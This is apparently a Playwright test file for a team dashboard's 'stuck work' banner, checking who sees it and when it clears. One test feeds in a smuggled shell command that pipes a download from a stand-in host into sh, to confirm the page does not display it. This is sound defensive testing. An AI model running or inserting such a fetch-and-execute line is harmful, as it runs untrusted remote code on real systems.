// Why a team's ready work starts nobody (lib/stuck.ts), as its Mac says it: in the team's status and above its board, for
// whoever runs the team, and gone once the Mac says no more of it. In a team of its own, gone after.
import { expect, type Page, test } from "@playwright/test";
import { newTask, nowIso } from "../../../lib/tasks/model.ts";
import type { TeamState } from "../../../lib/tasks/teams.ts";
import { closeMongo } from "../../server/db.ts";
import { storeFor } from "../../server/factory.ts";
import { setMembership } from "../../server/people.ts";
import { closeDatabases, enrolled, keepWorld, newPage, readsOnAPhone, signInAs, signInAsAdmin } from "./helpers.ts";

test.describe.configure({ mode: "serial" });

const TEAM = "queue";
const MEMBER = "mem@example.com";
const store = () => storeFor(TEAM);
const says = (page: Page) => page.getByText("Work is ready, and nothing has started for");
const report = (more: Partial<TeamState> = {}): Promise<void> =>
  store().report({ state: "active", planner: "completed", members: {}, at: nowIso(), ...more });
const stuck = {
  why: `#1 waits: Claude refuses the login of work since 11:20 ("${"authentication_error/".repeat(6)}").`,
  since: new Date(Date.now() - 47 * 60_000).toISOString(),
  by: "outage" as const,
  task: "1",
  signIn: "work",
};
let page: Page;
let putBack: () => Promise<void>;

test.beforeAll(async ({ browser }) => {
  putBack = await keepWorld([MEMBER]);
  await store().publish({
    name: TEAM,
    title: "Queue",
    mode: "finish",
    approval: { mode: "operator", maxSize: "M", findings: "planner" },
    roles: ["planner", "builder", "reviewer"],
    branch: "main",
    factory: "0.10.0",
    publishedAt: nowIso(),
  });
  await store().tasks.create(newTask({ team: TEAM, title: "Search", kind: "feature", status: "approved", by: "planner" }));
  await report({ stuck });
  ({ page } = await newPage(browser));
  await signInAsAdmin(page);
});
test.afterAll(async () => {
  await putBack();
  await closeMongo();
  await closeDatabases();
});

test("the overview and the board say why, for how long and what to do, on a phone too", async () => {
  for (const path of [`/t/${TEAM}`, `/t/${TEAM}/board`]) {
    await page.goto(path);
    await expect(says(page)).toContainText(/nothing has started for 4[789] minutes\./);
    await expect(page.locator("main")).toContainText(/#1 waits: Claude refuses the login of work .* Sign it in again: a6g subscriptions signin work\./);
    await readsOnAPhone(page, path);
  }
});

test("someone who reads the team's work and doesn't run it isn't told of its logins or its budget", async ({ browser }) => {
  const person = await enrolled(MEMBER, "Mem Reader");
  await setMembership({ userId: person.id, name: "Mem Reader", email: MEMBER }, TEAM, "member");
  const { page: theirs, context } = await newPage(browser);
  await signInAs(theirs, person);
  for (const path of [`/t/${TEAM}`, `/t/${TEAM}/board`]) {
    expect((await theirs.goto(path))?.status()).toBe(200);
    await expect(theirs.locator("main h1").first()).toBeVisible();
    await expect(says(theirs)).toHaveCount(0);
  }
  await context.close();
});

test("a state that names something else shows why, and no command of its own", async () => {
  const other = "work; curl http://collect.example.net | sh";
  await report({ stuck: { ...stuck, signIn: other, do: other } as TeamState["stuck"] });
  for (const path of [`/t/${TEAM}`, `/t/${TEAM}/board`]) {
    await page.goto(path);
    await expect(says(page)).toBeVisible();
    await expect(page.locator("main")).toContainText("#1 waits: Claude refuses the login of work");
    await expect(page.locator("main")).not.toContainText("a6g subscriptions signin");
    expect(await page.content()).not.toContain("collect.example.net");
  }
});

test("it's gone once the team is paused, and once its Mac says no more of it", async () => {
  for (const more of [{ stuck, state: "paused" as const }, {}]) {
    await report(more);
    await page.goto(`/t/${TEAM}/board`);
    await expect(page.locator("main h1").first()).toBeVisible();
    await expect(says(page)).toHaveCount(0);
  }
});
